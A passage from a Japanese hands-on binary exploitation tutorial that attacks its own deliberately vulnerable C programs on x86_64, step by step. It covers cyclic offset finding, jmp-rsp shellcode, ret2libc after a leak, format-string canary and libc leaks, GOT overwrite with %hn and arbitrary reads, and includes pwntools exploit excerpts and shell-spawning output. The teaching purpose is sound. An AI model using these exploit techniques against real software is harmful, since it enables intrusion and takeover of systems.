- **BTI（Branch Target Identification / ARMv8.5）** … 間接分岐の行き先制限（Intel IBT 相当）。
- **MTE（Memory Tagging / ARMv8.5、Android で採用拡大）** … メモリとポインタにタグを付け、はみ出しや解放後使用を**実行時に検知**。制御フロー対策ではなく「バグ自体を捕まえる」新世代。

**昔の環境で“問題”になった理由**は、要するに本教材で外していく防御が**そもそも存在しなかった**からです:

- スタックが実行可能（W^X 無し）→ 置いた機械語がそのまま動く（＝レベル1の世界）。
- アドレスが固定（ASLR 以前）→ 飛び先を**決め打ち**できた。
- `gets()` のような**境界チェック皆無の API** が標準ライブラリに普通にあった（`gets` は C11 で標準から削除。現在のコンパイラも受け付けない → [番外編](#番外編その他のパターン)）。

裏返せば、本教材で「レベルを上げる＝防御を有効化する」作業は、
**この数十年で CPU・OS・コンパイラ・言語が積み上げてきた歴史を、1 段ずつ追体験する**ことに他なりません。

---

## 3. 環境を準備する

実践（gdb でのオフセット特定 〜 `exploit*.py` の実行）には以下が必要です（Ubuntu 26.04 で確認）。

```bash
sudo apt update
sudo apt install -y \
  build-essential gdb \
  python3-pwntools \
  checksec \
  python3-ropgadget
```

**root を使えない場合。** コンパイラと gdb さえあれば段階の大部分は動きます。`pwntools` は
venv に入れられるので、sudo 無しでも攻略スクリプトは書けます。

ただし **`checksec` / `ROPgadget` の単体コマンドは pwntools に同梱されません**（実測: pwntools
4.15.0 の console script は `pwn` の1本だけ、`ROPgadget` は別ディストリビューション）。venv でも
`pwn checksec ./hello` はそのまま使えます（実測）。`checksec` コマンドが欲しいときは apt の
`checksec` パッケージが要ります（この箱では `/usr/bin/checksec` は Debian パッケージ由来）。

```bash
# 本教材は pwntools 4.x で検証済みのためメジャー版を固定して再現性を保つ（T270）
python3 -m venv .venv && .venv/bin/pip install 'pwntools>=4.11,<5'   # sudo 不要
.venv/bin/python exploit_x64.py --level Lv7                        # この venv で実行する
```

`qemu-user`（付録A・付録D の cross 実行）だけは apt が要ります。ホストと同じ
アーキテクチャの段階（この箱なら aarch64）は qemu 無しで走るので、まずはそちらを。

| やりたいこと | 使うコマンド | 補足・詳細 |
| --- | --- | --- |
| 自アーキの段階を試す | `make aarch64`（または `make verify-native`） | ホストの `cc` でビルド（qemu 不要） |
| x86_64 をクロスで試す | `make x64 && ./verify_x64.sh --quick` | 要 `qemu-user` + `gcc-x86-64-linux-gnu`（[付録D.1](#d1-この箱aarch64で-x86_64-を動かす)） |
| 32bit ARM (armhf) を試す | `make armhf && ./verify_armhf.sh --quick` | 要 `qemu-arm` + `gcc-arm-linux-gnueabihf`（[付録D.3](#d3-32bit-armarmhf)） |

- **build-essential / gdb** … ビルドとデバッグ（オフセット特定）。
- **python3-pwntools** … 攻略スクリプトの中核（`ELF` / `ROP` / `process` / I/O を肩代わり）。
- **checksec** … 保護状況（Canary / NX / PIE / RELRO）の一覧表示。
- **python3-ropgadget** … `ROPgadget` コマンド。ガジェット探索。

```console
# ASLR が有効か確認（2 = フル有効）。レベル2以降はこの状態のまま攻略します
$ cat /proc/sys/kernel/randomize_va_space
2
```

> 任意: `pwndbg`（GDB 拡張）や `one_gadget` があるとさらに楽になります。

---

## 4. x86_64 を攻略する（Lv1〜Lv22・Lv10 は欠番＋番外）

> 🎯 **この章の前提・到達目標（自己確認）**
> - **前提**: `§0` のスタック構造・用語、および `make x64` が通っていること。
> - **到達目標**: ① 緩和策 1 つ追加するごとに攻撃条件がどう狭まるか説明できる、② 「リーク → ベース計算 → 制御奪取」の流れと代替路（総当たり・部分書換え・ret2dlresolve）を区別できる。
> - **構成の注意**: この章の見出し「レベル N」は講義順、`LvN` は `--level` の段階 ID です。SROP（`Lv14`）と `mprotect`（`Lv17`）の詳解はそれぞれ [付録D.6](#d6-x64-の-srop-段階qemu-越しに通した) と [付録D.1](#d1-この箱aarch64で-x86_64-を動かす) に独立節があります（計 22 段階）。

この章の「レベル N」は**講義の通し番号**で、CLI の `--level` が取る `LvN` とは別物です
（番外や並べ替えのぶんだけずれます）。対応は次のとおり。

| この章のレベル | `--level` | | この章のレベル | `--level` |
| --- | --- | --- | --- | --- |
| レベル1 | `Lv1` | | レベル9 | `Lv20` |
| レベル2 | `Lv2` | | レベル10 | `Lv16` |
| レベル3 | `Lv3` | | レベル11 | `Lv21` |
| レベル4 | `Lv4` | | レベル12 | `Lv13` |
| レベル5 | `Lv5` | | レベル13 | `Lv18` |
| レベル6 | `Lv6` | | レベル14 | `Lv22` |
| レベル7 | `Lv15` | | レベル15 | `Lv12` |
| レベル8 | `Lv19` | | レベル16 | `Lv11` |

台帳（`levels_x64/registry.py`）は 21 段階で、`Lv10` は欠番です（講義10「ret2libc」は `Lv3` が兼ねる）。
全体の対応表は 5.27、段階の一覧は `./exploit_x64.py --list` で出ます。

> ⚠️ **この章のコマンドは `x64/` のバイナリを使います。最初に `make x64` を1回走らせてください。**
> 段階は `x64/hello_vuln` のような `x64/` の中を開きます（`x64qemu.py`）。`make hello_vuln` は
> **ホストの `cc` でリポジトリ直下に作る**ので、x64 の段階はそれを見ません（実測: `x64/` が無い状態で
> `make hello_vuln` のあと `./exploit_x64.py --level Lv1` を叩くと `FileNotFoundError` で rc=1。
> `x64/hello_vuln` が既にあれば、その古い成果物を開いて走ってしまいます）。`make x64` は
> `x86_64-linux-gnu-gcc` で `x64/` にクロスビルドするので、ホストの aarch64 バイナリは壊しません。
>
> x86_64 以外のホストでは x64 の段階は qemu 越しに走ります。**Lv1 だけは qemu では実演できません**
> （qemu-user はゲストのスタックを `rw-` にマップするので `-z execstack` が効かない。実測 SIGSEGV）。
> ネイティブの x86_64 なら Lv1 も通ります。

ここからが本編です。まずは題材 `hello.c`（`buf` の溢れ）のままで、**ソースには手を加えずビルドオプションだけ**を変えて防御を 1 段ずつ強くしていきます（レベル1〜4）。レベル5 からは、**防御はそのままでバグの種類を差し替えて**いきます（書式文字列 → `read()` → グローバル配列）。
（一部のレベルでは、現実の規模のプログラムなら必ず持っている ROP ガジェットを、補助ファイル [`gadgets.S`](./gadgets.S) で供給します）。

> ℹ️ 以降のログに出てくるアドレス（`0x...`）は、実行環境や ASLR によって**毎回変わります**。
> スクリプトが自動で計算するので、あなたの手元で値が違っても問題ありません。

### レベル 1: 緩和策なし → 一撃で `/bin/sh`

まず防御を全部外したバイナリ `hello_vuln` を作ります。

```console
$ make x64
built: hello hello_vuln hello_vuln_aslr ...

$ checksec --file=./x64/hello_vuln
RELRO           STACK CANARY      NX            PIE             RPATH      RUNPATH	Symbols		FORTIFY	Fortified	Fortifiable	FILE
Partial RELRO   No canary found   NX disabled   No PIE          No RPATH   No RUNPATH   35 Symbols	  No	0		0		./x64/hello_vuln
```

**カナリア無し / NX 無効（スタックが実行可能）/ PIE 無効（アドレス固定）**。これなら「スタックにシェルコードを置いて実行」が素直に成立します。

#### ① gdb で「オフセット」を特定する

リターンアドレスを上書きするまで何バイト必要かを、**循環パターン (cyclic)** で一発特定します。

```console
$ /usr/bin/python3 -c 'from pwn import *; open("pattern.txt","wb").write(cyclic(600))'
$ gdb -q -batch -ex 'run < pattern.txt' -ex 'x/gx $rsp' ./x64/hello_vuln
...
Program received signal SIGSEGV, Segmentation fault.
0x000000000040119f in main ()            # main の `ret` 命令でクラッシュ
0x7fffffffdf28: 0x6361617263616171       # ret が飛ぼうとした値（=リターンアドレスの位置に書き込まれた値）

$ /usr/bin/python3 -c 'from pwn import *; print(cyclic_find(0x6361617263616171 & 0xffffffff))'
264
```

**オフセット = 264 バイト**（`buf[256]` ＋ 保存 RBP の 8 バイト）。その直後がリターンアドレスです。

> 🔧 `x64/hello_vuln` は **x86_64 のバイナリ**です。aarch64 ホストの `gdb` は x86_64 を読めないので、
> `gdb-multiarch` を使ってください（`gdb-multiarch -q -batch -ex 'set architecture i386:x86-64' ...`）。
> 素の `gdb` で開くと `[Inferior 1 exited normally]` になり、`$rsp` も見えません（実測）。

> 上の `$rsp` と 264 は x86_64 の話です。**aarch64 では同じ手順がそのままでは通りません。**
> 理由はフレームの並びで、aarch64 は関数の prologue（`stp x29, x30, [sp, #-272]!`）が保存 x29/x30 を `buf` より低いアドレスに置くためです（5.1〜5.2 参照）。
> 保存 `x30` は **バッファより低いアドレス**に入り、溢れは上（呼び出し元のフレーム）へ抜けます。
> 実測: ホストの `cc` で作った `hello_vuln`（= `hello.c`、`main` の中に `char buf[256]`）に
> 600 / 1024 / 8000 バイトを流しても **rc=0 で正常終了**し、戻り先は奪えません。
> `main` は `__libc_start_call_main` に戻ったあと `exit()` を呼ぶので、壊れた戻り先が
> 使われないためです。aarch64 で戻り先を奪うには、`char buf[]` を **別の関数**に置いて
> その関数の保存 `x30`（= `main` のフレーム側）を上書きします。第5章の題材
> `hello_aarch64` はその形（`vuln()` から `main` へ戻る）で作ってあります。
> aarch64 のオフセットは `$sp`・`$x29`・`$x30` を見て測り直してください。
（このビルドはカナリア無し。前章の図のようにカナリアがある場合は、その 8 バイトぶん後ろの +280 がリターンアドレスになります）。

#### ② 攻略方針：`jmp rsp` でシェルコードへ飛ぶ

NX が無効なので、buf に置いたシェルコードを実行できます。問題は**その置き場所のアドレスをどう知るか**。
ここでは古典的なテクニックを使います。

> `main` が `ret` した直後、`RSP` は「リターンアドレスの 1 つ後ろ」＝**シェルコードを置いた場所**を指しています。
> だからリターンアドレスを **`jmp rsp`** にすれば、スタックがどこに置かれても（＝ASLR があっても）シェルコードへ飛べます。

ペイロードの組み立て:

```text
オフセット:  0                264         272
            ┌────────────────┬───────────┬──────────────────┐
ペイロード:  │   'A' × 264    │  jmp rsp  │   シェルコード     │
            └────────────────┴───────────┴──────────────────┘
                              (リターンアドレス)
```

実行の流れ（RSP の動き）:

```text
(1) main の ret 直前   ...│ jmp rsp │ shellcode │   RSP は jmp rsp の位置を指す
(2) ret を実行         RIP = jmp rsp,  RSP が 8 バイト進んで shellcode の先頭を指す
                       ...│ jmp rsp │ shellcode │
                                     ↑ RSP
(3) jmp rsp を実行     RIP = RSP = shellcode の先頭 → そのまま実行 → /bin/sh 起動
```

ポイントは「**シェルコードの絶対アドレスを知らなくていい**」こと。`ret` が動かした RSP をそのまま飛び先にするので、ASLR でスタックがどこに来ても当たります。

#### ③ `levels_x64/lv01_shellcode.py` で `/bin/sh` を起動

[`levels_x64/lv01_shellcode.py`](./levels_x64/lv01_shellcode.py) が組み立てを全部やってくれます。下は**要点だけ抜いた抜粋**で、そのまま貼っても動きません（`from .common import *` が `ELF` / `flat` / `asm` / `shellcraft` / `find_jmp_rsp` を供給していて、`find_jmp_rsp` はこの段階の内部ヘルパ）。実行は `./exploit_x64.py --level Lv1` です。

```python
io = process("./x64/hello_vuln", aslr=False)   # レベル1は検証簡略化のため ASLR 無効
libc = io.libc
jmp_rsp = find_jmp_rsp(libc)               # 空白バイトを含まない jmp rsp を選ぶ
shellcode = asm(shellcraft.execve("/bin/sh",
                 ["/bin/sh","-c","id;hostname;echo${IFS}PWNED_BY_HELLO_EXPLOIT"], 0))
payload = flat(b"A"*264, p64(jmp_rsp), shellcode)
io.sendline(payload); io.shutdown("send")
```

```console
$ ./exploit_x64.py --level Lv1
[*] jmp rsp   = 0x1555552de5aa
[+] 起動した /bin/sh の出力:
    uid=1000(takano32) gid=1000(takano32) groups=1000(takano32),4(adm),...
    atom
    PWNED_BY_HELLO_EXPLOIT
```

`id` / `hostname` が動き、`/bin/sh` を起動できました。🎉

> ⚠️ **この出力はネイティブの x86_64 ホストでの実測です。** aarch64 ホスト（qemu 越し）では
> `./exploit_x64.py --level Lv1` は **`RESULT: Lv1 FAIL`** になります（実測）。qemu-user がゲストの
> スタックを `rw-` にマップするので `-z execstack` を再現できず、シェルコードが SIGSEGV します。
> **段階の欠陥ではなく qemu の制約**なので、`verify_x64.sh` もこの段階だけ SKIP 扱いにしています
> （`SKIP Lv1: qemu-user はゲストのスタックを rw- でマップするため…`）。ネイティブ x86_64 の CI
> ジョブでは Lv1 も PASS します。

> 📝 **コラム：`scanf("%s")` 由来の 2 つの制約**（以降ずっと効いてきます）
> 1. ペイロードは `scanf` が読む 1 トークン。**空白バイト**（`0x09 0x0a 0x0b 0x0c 0x0d 0x20`）を含むとそこで切れる
>    → アドレスやガジェットは空白を含まないものを選ぶ。
> 2. コマンド文字列にスペースを使えない → シェルの `${IFS}`（既定で空白）で代用（`echo${IFS}PWNED` = `echo PWNED`）。
>
> 💭 **コラム：なぜ対話シェルでなくコマンド埋め込み？**
> `while(scanf)` を抜けるには EOF が必要で、EOF を送ると標準入力も閉じ、`system("/bin/sh")` の対話シェルは即終了します。
> そこで `/bin/sh -c "<コマンド>"` を `execve` し、標準入力に依存せず実行結果を見せています。

### レベル 2: ASLR を有効化 → 突破口 A

レベル1は `aslr=False` でズルをしていました。**ASLR を有効（`randomize_va_space=2`）のまま**やってみます。

`hello` には実は**深刻な手詰まり**があります（`levels_x64/lv02_aslr.py` 実行中に確認できます）。

1. **リーク口が無い** … echo は自分の入力を返すだけ。アドレスは漏れない。
2. **引数ガジェットがほぼ無い** … `pop rdi` すら無い（`pop rbp` 程度）。
3. **入力が貧弱** … `scanf("%s")` は空白で切れ、1 トークンしか読めない。

この 3 重苦で「リークして ret2libc」という王道が**素のバイナリでは成立しません**。
そこで `hello.c` は変えず、現実のプログラムなら当然ある ROP ガジェットを [`gadgets.S`](./gadgets.S) で補います。

**突破口 A の発想**：レベル1の `jmp rsp` は libc から取っていたので libc ベース（＝ASLR で変動）が必要でした。
`gadgets.S` に `jmp rsp` を入れれば、`-no-pie` なので**そのアドレスは固定**。すると**libc もスタックのアドレスも一切知らずに**シェルコードへ飛べます。

```console
$ make x64                                  # この章の題材は x64/ にまとめて作る
$ cat /proc/sys/kernel/randomize_va_space   # ← 2 のまま（ASLR 有効）
2
$ ./exploit_x64.py --level Lv2
[*] jmp rsp (fixed) = 0x401184
[+] ASLR 有効のまま起動した /bin/sh の出力:
    uid=1000(takano32) ... / atom / PWNED_WITH_ASLR_ON
```

ペイロードに**可変アドレスを 1 つも含めない**のがコツ。固定の `jmp_rsp` ＋ シェルコードだけなので、ASLR を何度引いても同じペイロードで通ります。

### レベル 3: NX も有効化 → リークして ret2libc

> ℹ️ ここが本教材で一番の難所です。細かい仕組みは読み飛ばして構いません。
> **「libc のアドレスをリークで知る → そのアドレスにある `system("/bin/sh")` を呼ぶ」** という流れだけ掴めれば十分です。

NX を有効にすると、スタックのシェルコードは実行できず、突破口 A は使えません。
残る道は **libc のアドレスをリークして ret2libc**。NX を有効にしたバイナリを用意します（`-z execstack` を外すだけ）。

```console
$ make x64
$ checksec --file=./x64/hello_vuln_nx     # NX enabled / No canary / No PIE
```

#### 1段目：libc アドレスをリークする（成功する）

`gadgets.S` の `pop rdi` ＋ 固定の `puts@plt` で、`puts@got`（＝libc 上の `puts` の実アドレス）を出力させます。

```text
[ 'A'×264 ] [ pop rdi ] [ puts@got ] [ puts@plt ] [ main ]
```

`puts(puts@got)` の出力から `libc_base = leak − libc.sym.puts` を計算できます。
リークからベースを出して ret2libc まで通すのは Lv3（`--level Lv3`）の経路です。Lv2 は「固定アドレスのガジェットだけで、ASLR 有効のまま通る」ことを示す段階で、リークは使いません（`levels_x64/lv02_aslr.py` にリーク用の補助関数は置いていません）。

```console
$ ./exploit_x64.py --level Lv5          # リークは Lv5 の出力で見える
[+] leaked canary = 0x1e15f87c16745200
[+] libc base     = 0xe614cc600000

# Lv2 自身はリークを出しません（`levels_x64/lv02_aslr.py` は固定ガジェットだけを使う経路）
```

#### 2段目：2 つの壁を越えて対話シェルへ

全体の流れはこうです:

```text
 ┌──────────┐  puts(puts@got)    ┌───────────┐  read(0,.bss)   ┌──────────────┐
 │ (1)リーク │ ─ で libc を漏らす → │ libc base │ ─ 2段目を受信 → │ (3) execve   │ → 対話シェル
 │  (1段目)  │                    │  を計算    │   ＆ pivot       │   /bin/sh    │
 └──────────┘                    └───────────┘                 └──────────────┘
        壁1: EOF が sticky で scanf 続行不可  → read syscall で回避
        壁2: pivot 先で system がスタック枯渇 → execve syscall で回避
```

ret2libc は「①リーク → ②リーク値で組んだチェーンを送る」の **2 ラウンド**が要りますが、`hello.c` のループには 2 つの壁があります。

- **壁1：stdio の EOF は sticky**。`while(scanf)` を抜けるには EOF が必要だが、一度 EOF を踏むと `clearerr` するまで以降の `scanf` は即 EOF を返す。→ `main` に戻っても 2段目を `scanf` で読めない。
  - **越え方**：stdio を捨て、生の **`read(2) syscall`** で `fd 0` から直接 2段目を受信。raw な fd は EOF が sticky でなく、空白バイト制約も無い（`gadgets.S` の `pop rax/rdi/rsi/rdx`＋`syscall`＋`pop rsp` で実現）。
- **壁2：pivot 先で `system()` がスタックを食い潰す**。受信先（`.bss`）に `rsp` を移すと、`system` が使うスタックが read-only 領域へ伸びて `SIGSEGV`。
  - **越え方**：スタックをほぼ使わない **`execve("/bin/sh")` の直接 syscall** にする。

```console
$ ./exploit_x64.py --level Lv3
[+] libc base = 0x7f127ea00000
[+] NX+ASLR 両有効のまま取得した /bin/sh の出力:
    uid=1000(takano32) ... / atom / PWNED_NX_AND_ASLR
```

`$` プロンプトの**本物の対話シェル** 🐚 で、スペース込みのコマンドも動きます。
**緩和策を盛っても最終的には乗っ取れる。ただし「素朴に 1 行」ではなく、壁を 1 枚ずつ剥がす作業になる**――これがレベル3の学びです。

> 🐛 **コラム：デバッグの軌跡**
> - リーク値の末尾に `0x0d` が混入してベースが狂った → PTY の出力変換 `OPOST`（`\n`→`\r\n`）を `termios` で無効化して解決。
> - sticky EOF は最小再現（`feof=1`）で確認。`read` syscall への切替が決め手。
> - 2段目が `read(0,…)=32` で届いていることを `strace` で確認してから `execve` に切替。

### レベル 4: デフォルト防御フル → リーク口が無いと詰む

ここまでは緩和策を外したり `gadgets.S` で補ったりしてきました。では**何も外さない素の `hello`**（`cc -Wall`、防御フル＋ASLR）はどうか。
[`levels_x64/lv04_default_prot.py`](./levels_x64/lv04_default_prot.py) で突こうとすると、**2 つの独立した壁**で乗っ取りに届きません。

**壁1：カナリアが検知して abort**。`buf` からリターンアドレスまで 280 バイト、間にカナリア（264 バイト目、最下位バイトは常に `0x00`）。
必ずカナリアを壊すので `__stack_chk_fail` で落ちます。

```text
$ ./exploit_x64.py --level Lv4
[1] 400 バイト入力の結果:
    stderr : *** stack smashing detected ***: terminated
    終了    : signal 6 (6=SIGABRT)
```

回避にはカナリアを**リーク**して埋め直す必要がありますが――

**壁2：そのリーク口が無い**。カナリアの最下位バイトは `0x00` で `puts`/`%s` はそこで止まり、しかも `scanf("%s")` は
読んだトークンを**必ず NUL 終端する**ので、カナリア LSB を上書きしても直後に NUL が入りリークが止まります。

```text
カナリアを漏らす古典技 = 「LSB の 00 を潰して、続きの上位バイトを print させる」

  scanf("%s") の場合（hello）            ← NUL 終端するので潰せない
  ┌──────────┬────┬────────────────┐
  │ 'A'×264  │ B  │ 00 ?? ?? ?? ...│   B で LSB を上書きしても、scanf が
  └──────────┴────┴────────────────┘   直後に NUL(00) を書く → print は停止
                    ↑LSB ↑ここに 00 が入る   → 漏れるのは 0 バイト（防御成功）

  read() の場合（hello_read / レベル6）   ← NUL 終端しないので漏れる
  ┌──────────┬────┬────────────────┐
  │ 'A'×264  │ B  │ c1 c2 c3 c4 ...│   NUL が入らない → print はカナリア
  └──────────┴────┴────────────────┘   上位 c1..c7 まで出力（リーク成立）
                    ↑LSB ↑カナリアの続きが丸見え
```

```console
[2] canary LSB 上書き後の echo:
    送った本体長: 265   echo 本体長: 265   漏れた canary 上位バイト数: 0   ← scanf は 0 バイト（漏れない）
```

カナリアも PIE ベースも libc ベースも**ただの 1 バイトも漏れない**。**この題材（単発の stdin で、fork サーバではない）**では、カナリア値もベースも分からないので PIE と ASLR の壁を越えられません。NX はここでは関係ありません —— NX を越えるのはコード再利用で、**その飛び先が分からない**のが痛いところです（リークを使わない道は Lv13 の総当たり / Lv18 の部分書き換え / Lv21 の ret2dlresolve）。
🛡️ **「バグは本物（クラッシュは確実）だが、デフォルト防御の下では乗っ取れない」**。
ただしこれは「リーク口が無い」ことに強く依存した結論で――次のレベルで覆ります。

### レベル 5: リーク口が 1 つあると陥落（書式文字列バグ）

`hello.c` の echo を **1 行だけ**変えた [`hello_fmt.c`](./hello_fmt.c)（[CWE-134: Use of Externally-Controlled Format String](https://cwe.mitre.org/data/definitions/134.html)）:

```c
printf("%s\n", buf);   // 安全版（hello.c）：buf は引数
printf(buf);           // この版（hello_fmt.c）：buf 自身が書式文字列 ＝ 書式文字列バグ
```

ビルドは**デフォルトのまま**（防御フル）。それでも [`levels_x64/lv05_fmt_leak.py`](./levels_x64/lv05_fmt_leak.py) は、この 1 個のリーク口（%p/%s によるメモリ読出し＝**CWE-125**）を起点に全防御を崩します。現実でも wu-ftpd の `SITE EXEC` バグ（**CVE-2000-0573**）のように、出力整形へのユーザー入力混入が情報漏えいと任意の書き換えへ直結します。

`%N$p` は「スタックの N 番目の値を 16 進で表示せよ」という意味。これでスタックの中身を覗き見できます:

```text
   入力 "%39$p.%41$p"  →  printf がスタックを順に読んで表示
                          ┌─────────────┐
                  %39$ → │ カナリア      │ → 0x....4800  (末尾 00 が目印)
                          ├─────────────┤
                  %41$ → │ libc 戻り番地 │ → 0xe614cc62a601
                          └─────────────┘
                                 │
        libc_base = 0xe614cc62a601 − 0x2a601 = 0xe614cc600000  （ASLR 突破）
```

1. `%N$p` でスタックを覗き、**カナリア（`%39$`）と libc 戻り先（`%41$`）をリーク**（`libc_base = 戻り先 − 0x2a601`）。ループのおかげで EOF 無しに何度でも読めます。
2. **リークしたカナリアを正しい位置に埋めたまま**オーバーフロー → `__stack_chk_fail` を通過。
3. libc ベースが分かるので **ret2libc で `system("/bin/sh")`**。
4. PTY のソフト EOF（Ctrl-D）でループを抜けて発火 → `fd 0` は開いたまま → **対話シェル**。

送り込むオーバーフロー payload の構造（カナリアを“正しい値で”埋めるのがミソ）:

```text
 ┌────────────┬──────────────┬─────────┬──────────── ROP チェーン ────────────┐
 │  'A' × 264 │ 本物のカナリア │ ダミーRBP│ pop rdi │ "/bin/sh"番地 │ ret │ system │
 └────────────┴──────────────┴─────────┴─────────┴─────────────┴────┴───────┘
              ↑ リークした値で埋める     └───────── ret で順に実行 ────────→ system("/bin/sh")
              （ここが正しければ検査を通過）        ret は 16 バイト整列のための調整
```

```console
$ ./exploit_x64.py --level Lv5                        # hello_fmt（防御フル）
[+] leaked canary = 0x2e948795c5372b00
[+] libc base     = 0x7fe22b000000
[+] デフォルト防御フル(Canary/NX/PIE/Full RELRO/ASLR)を破って得たシェル:
    uid=1000(takano32) ... / atom / PWNED_FULL_MITIGATION
```

| 防御 | `hello`（リーク口なし） | `hello_fmt`（`printf(buf)` 1 個追加） |
| --- | --- | --- |
| カナリア | 検知 abort、漏らせない | `%39$p` でリークして埋め直し |
| PIE / ASLR | アドレス不明で手詰まり | `%41$p` で libc をリーク、ret2libc 成立 |
| 結果 | **乗っ取り不可** | **対話シェル** |

**この題材では、リークが無いあいだ緩和策が効きます。たった 1 つの情報漏えいで、カナリアも PIE も ASLR も同時に無効化されます**（NX は元からコード再利用で越えられる。リークが要るのは飛び先を決めるため）。

### レベル 6: 入力 API を `read()` にしただけでも陥落

書式文字列バグが無くても陥落する例。[`hello_read.c`](./hello_read.c) は `hello.c` の**入力 API だけ**を変えています。

```c
scanf("%s", buf);     // hello.c：読んだトークンを必ず NUL 終端する
read(0, buf, 512);    // hello_read.c：NUL 終端しない（生バイトをそのまま置く）
```

出力は `hello.c` と同じ**安全な** `printf("%s\n", buf)` のまま。それでも `read` は NUL 終端しないため、
buf の末尾に NUL を置かずに溢れさせると `printf("%s")` がカナリア上位 7 バイトやリターンアドレス（＝libc 内の番地）まで読み出して漏らします。
（具体的な仕組みはレベル4の「`scanf` と `read` の対比図」を参照）。
[`levels_x64/lv06_read_leak.py`](./levels_x64/lv06_read_leak.py) は、これでカナリアと libc をリークし ret2libc します。

```console
$ ./exploit_x64.py --level Lv6
[+] leaked canary = 0x294d5f9aae3d4800
[+] libc base     = 0x781991e00000
[+] 書式文字列バグ無し・read() の非 NUL 終端だけでデフォルト防御フルを破ったシェル:
    uid=1000(takano32) ... / atom / PWNED_READ_NOFMT
```

レベル4で「`scanf` だから詰む」と言ったのは、まさに `scanf` が NUL 終端するから。**入力 API を `read` にしただけ**でリーク口が開き、防御フルでも陥落します。

### レベル 7: 部分 RELRO の GOT を書き換える（aarch64 の Lv15 と対）

ここまでは Full RELRO だったので、GOT は起動時に読み取り専用へ固められていて書けませんでした。ビルドフラグを1つ変えて `-Wl,-z,relro,-z,lazy` にすると **Partial RELRO** になり、`printf@got` が書き込み可能なまま残ります。題材は同じ [`hello_fmt.c`](./hello_fmt.c) をそのフラグでビルドした `hello_fmt_lazy`（`hello_fmt` は full、`hello_fmt_lazy` は partial。**違いはこの1点だけ**）。

```console
$ checksec --file=x64/hello_fmt      --output=json   # "relro":"full"
$ checksec --file=x64/hello_fmt_lazy --output=json   # "relro":"partial"
```

`printf@got` を `system` に差し替えれば（書式文字列経由の任意書き込み＝**CWE-134 / CWE-123**）、次の `printf(buf)` が `system(buf)` になり、入力がそのままコマンドとして走ります。カナリアもリターンアドレスも触らないので、`buf[256]` に対してペイロードは 128 バイトで足ります。

リークは2つ。x86_64 は可変長引数の 1〜5 番がレジスタ、6 番からスタックで、この題材は `buf` の先頭がちょうど 6 番です（`buf` のオフセット `off` は `6 + off/8` 番）。

| index | 中身 | 使い道 |
| --- | --- | --- |
| `%39$p` | カナリア（buf+264） | 今回は使わない |
| `%41$p` | libc の戻り先（libc+0x2a601） | libc base |
| `%45$p` | `main` そのもの（PIE+0x11a9） | PIE base |

書き込みは `%hn` を**4 回**（`system` のアドレスは 6 バイトだが、実装は 4 ハーフワードに区切って書く。上位 2 バイトには 0 を書くので、実質は下位 6 バイトの書き換え）。ポインタは書式文字列の後ろに 8 バイトずつ並べ、`buf+96` が 18〜21 番に対応します。アドレスは上位に `0x00` を含みますが、**引数は書式文字列の解析ではなくスタックから読まれる**ので、`0x00` で書式が終わっても後ろのポインタは引数として生きています（書式指定子は全部 `0x00` より前に置く）。

```console
$ ./exploit_x64.py --level Lv15
pie=0x555555556000 libc=0xe64262a00000 printf@got=0x55555555a010 system=0xe64262a5c560 (attempt 1, payload=128B)
GOT_OVERWRITE_LV15
uid=1001(takano32) gid=1001(takano32) groups=...
```

実測は 10 回で **10/10**（全部 attempt 1）。判定は書き換え後の `printf("id")` が `system("id")` として走った `uid=` で、ペイロード自身の echo では見ていません。

**対照実験（1フラグ差）。** 「Partial RELRO だから通った」を言い切るために、まったく同じペイロードを Full RELRO 版の `hello_fmt` に撃ちます。GOT が読み取り専用ページなので `%hn` の書き込みが SIGSEGV になり、シェルは取れません。

```console
$ ./exploit_x64.py --level Lv15
... （Partial RELRO 版でシェル）
[対照] full RELRO に同じペイロード: rc=-11 シェル取得=しない
CONTROL_FULL_RELRO_BLOCKS_WRITE
```

実測 10 回で **10/10 とも「本番は成功・対照は rc=-11 で失敗」**。スクリプトは対照まで通ったときだけ 0 で終わるので、`verify_x64.sh` の PASS は「Partial RELRO で通る」と「Full RELRO では通らない」の両方を意味します。

> ⚠️ **qemu 越しの注意**：ゲストの PIE が固定なので、この箱では `%45$p` が毎回同じ値になる（測定値と理由は[付録D.5](#d5-qemu-越しの検証をどこまで信用するか)）。スクリプト側は固定値を使わず、リーク値から `main` のオフセットを引いて base を出しています。

### レベル 8: `%s` で任意の場所を読む（aarch64 の Lv19 と対）

`%s` は引数を**アドレス**として扱い、その先を NUL まで出力します（[CWE-125: Out-of-bounds Read](https://cwe.mitre.org/data/definitions/125.html) / [CWE-134](https://cwe.mitre.org/data/definitions/134.html)）。書式文字列バグの読み出し側は、ここまで来ると「リーク口」ではなく**任意読み出し**です。題材は Lv5 と同じ [`hello_fmt`](./hello_fmt.c)（Full RELRO のままでよい。GOT は**書けないが読める**）。

読み出しは `buf+96` に目的のアドレスを 8 バイト置いて `%18$s`（実測: 18 番 = buf+96）。埋めは `\x00` にします。`scanf("%s")` は NUL を普通のバイトとして書くので、printf 側は書式の直後で止まり、余計な文字が混ざりません。

流れは3手。

1. `%45$p` で PIE（`main` のアドレス）
2. `%s` で `putchar@got` を読み、libc のベースを出す
3. libc の先頭を読んで `\x7fELF` を確認する（それらしい値で終わらせない自己検証）

```console
$ ./exploit_x64.py --level Lv19
  printf@got=0x555555559fc8 は 0 バイトしか読めない
pie=0x555555556000 putchar@got=0x555555559fb8 -> 0xeaeb6ec90e80 libc=0xeaeb6ec00000
libc 先頭 4 バイト: b'\x7fELF' (attempt 1)
ARBITRARY_READ_LV19
```

実測は 10 回で **10/10**（9 回が attempt 1、1 回は libc のベースに `0x20` が混じって読めず attempt 2）。

罠が2つ。

- **`printf@got` は空になる。** `printf` のアドレスは下位バイトが `0x00` のことが多く、`%s` は 1 バイトも出さずに終わります。この題材の実測では `printf@got` が 0 バイト、`putchar@got` が 6 バイト。GOT エントリを決め打ちせず、読めた長さで選ぶ
- **アドレスに空白バイトが混じると撃てない。** `scanf("%s")` は `0x09〜0x0d` と `0x20` で切れるので、libc のベースに `0x20` が入った回はプロセスごとやり直す

### レベル 9: 静的リンク（libc 無し）で syscall を直に組む（aarch64 の Lv20 と対）

題材は [`hello_static.c`](./hello_static.c) を `-static -no-pie -fno-stack-protector` でビルドしたもの。**libc.so が無い**ので、ここまでの手札（ret2libc / GOT 書き換え / `%s` のリーク）は全部使えません。代わりに libc.a のコードがバイナリに取り込まれているので、`syscall` のガジェットはいくらでもあります。

